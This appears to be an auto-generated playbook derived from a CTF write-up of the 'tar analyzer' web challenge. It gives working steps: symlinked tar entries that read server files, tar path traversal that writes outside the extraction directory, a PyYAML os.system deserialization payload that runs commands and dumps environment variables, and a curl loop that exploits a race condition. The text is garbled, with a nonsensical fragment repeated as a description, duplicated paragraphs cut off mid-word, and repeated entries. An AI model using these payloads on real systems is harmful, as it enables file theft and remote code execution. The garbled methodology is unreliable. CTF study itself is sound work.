# Defenit-CTF Write-Up - tar analyzer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FB58034445EB1AA`
> Repository: Neptunians/defenit-ctf
> Original path: 2020/tar-analyzer/README.md
> Source: https://github.com/Neptunians/defenit-ctf/blob/902f0897c51d9e7a53f19ce21ad4473f239e32b0/2020/tar-analyzer/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2020
**Difficulty:** 

## Description

In the sample above, I can read the config.yaml file on the server after uploading config.tar. "Sadly", the flag is not there.

## Concept

No file Create Payload file Load the same way as the target It lives!

## Objective

Reproduce the documented solution for Defenit-CTF Write-Up - tar analyzer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Used symlinks with relative paths, inside the uploaded tarfile, to read any file in the target server.
- 2. Used Zip Sliping to write files in the source directory.
- 3. Tested the PyYAML vulnerability (locally) to check if the application code is flawed
- 3. Tested the PyYAML vulnerability (locally) to check if the application code is flawed (command 2)

## Tools

curl, python, file

## Phases

### exploitation: 1. Used symlinks with relative paths, inside the uploaded tarfile, to read any file in the target server.

In the sample above, I can read the config.yaml file on the server after uploading config.tar. "Sadly", the flag is not there.

**Expected:** $ ln -s ../../config.yaml config.txt
$ tar cvf config.tar config.txt
config.txt

### exploitation: 2. Used Zip Sliping to write files in the source directory.

Created a tarball with relative paths in the inner files, using the tarfile Python package.

```bash
echo “Up One Level” > ../nivel.txt
python
Python 3.7.4 (default, Aug 13 2019, 20:35:49)
[GCC 7.3.0] :: Anaconda, Inc. on linux
Type “help”, “copyright”, “credits” or “license” for more information.
>>> import tarfile
>>> tar = tarfile.open(“uplevel.tar”, “w”)
>>> tar.add(“../nivel.txt”)
>>> tar.close()
>>> quit()
tar tvf uplevel.tar
tar: Removing leading `../’ from member names
-rw-r — r — neptunian/neptunian 17 2020–06–11 16:28 ../nivel.txt
```

### analysis: 3. Tested the PyYAML vulnerability (locally) to check if the application code is flawed

No file Create Payload file Load the same way as the target It lives!

```bash
cat /tmp/nep.txt
cat: /tmp/nep.txt: No such file or directory
```

### analysis: 3. Tested the PyYAML vulnerability (locally) to check if the application code is flawed (command 2)

No file Create Payload file Load the same way as the target It lives!

```bash
cat sample.yaml
!!python/object/apply:os.system [
 !!str “find ../ > /tmp/nep.txt”,
]
```

### analysis: 3. Tested the PyYAML vulnerability (locally) to check if the application code is flawed (command 3)

No file Create Payload file Load the same way as the target It lives!

```bash
python
Python 3.7.4 (default, Aug 13 2019, 20:35:49)
[GCC 7.3.0] :: Anaconda, Inc. on linux
Type “help”, “copyright”, “credits” or “license” for more information.
>>> from yaml import *
>>> fp = open(‘sample.yaml’, ‘rb’)
>>> config = load(fp.read(), Loader=Loader)
>>> quit()
cat /tmp/nep.txt
../
../other_files.txt
../f528764d624db129b32c21fbca0cb8d6
../9eea719ae29960691c72dac70bd0a33a
../9eea719ae29960691c72dac70bd0a33a/config2.txt
$
```

### flag_recovery: 4. Used Race Condition to get the flag

Since initialize() and hostcheck() are called in sequence, there is a very small window of opportunity here. I believe multiple tar uploads would not work because the request takes too long, in comparison with the /admin call. I created a tar file with 5000 (yes, thousands) of config.yaml files to force a loop in the extractall() call. Organizers: Sorry to upload 5MB files. You forced me to do it :innocent: I used the following final yaml payload (I know everybody else tried reverse shells becau

```text
import tarfile

tar = tarfile.open("nep3.tar", "w")
for i in range(1,5000):
    tar.add("../../config.yaml")

tar.close()
```

**Expected:** for i in $(seq 1 100); do curl http://target_host/admin/; done

### flag_recovery: 4. Used Race Condition to get the flag (command 2)

Since initialize() and hostcheck() are called in sequence, there is a very small window of opportunity here. I believe multiple tar uploads would not work because the request takes too long, in comparison with the /admin call. I created a tar file with 5000 (yes, thousands) of config.yaml files to force a loop in the extractall() call. Organizers: Sorry to upload 5MB files. You forced me to do it :innocent: I used the following final yaml payload (I know everybody else tried reverse shells becau

Documented artifact:
!!python/object/apply:os.system [
  !!str "ls -l / > /tmp/owned3.txt; env >> /tmp/owned3.txt; netstat -an >> /tmp/owned3.txt",
]

**Expected:** for i in $(seq 1 100); do curl http://target_host/admin/; done

## Source

- Repository: `Neptunians/defenit-ctf`
- Path: `2020/tar-analyzer/README.md`
- Commit: `902f0897c51d9e7a53f19ce21ad4473f239e32b0`
- URL: https://github.com/Neptunians/defenit-ctf/blob/902f0897c51d9e7a53f19ce21ad4473f239e32b0/2020/tar-analyzer/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
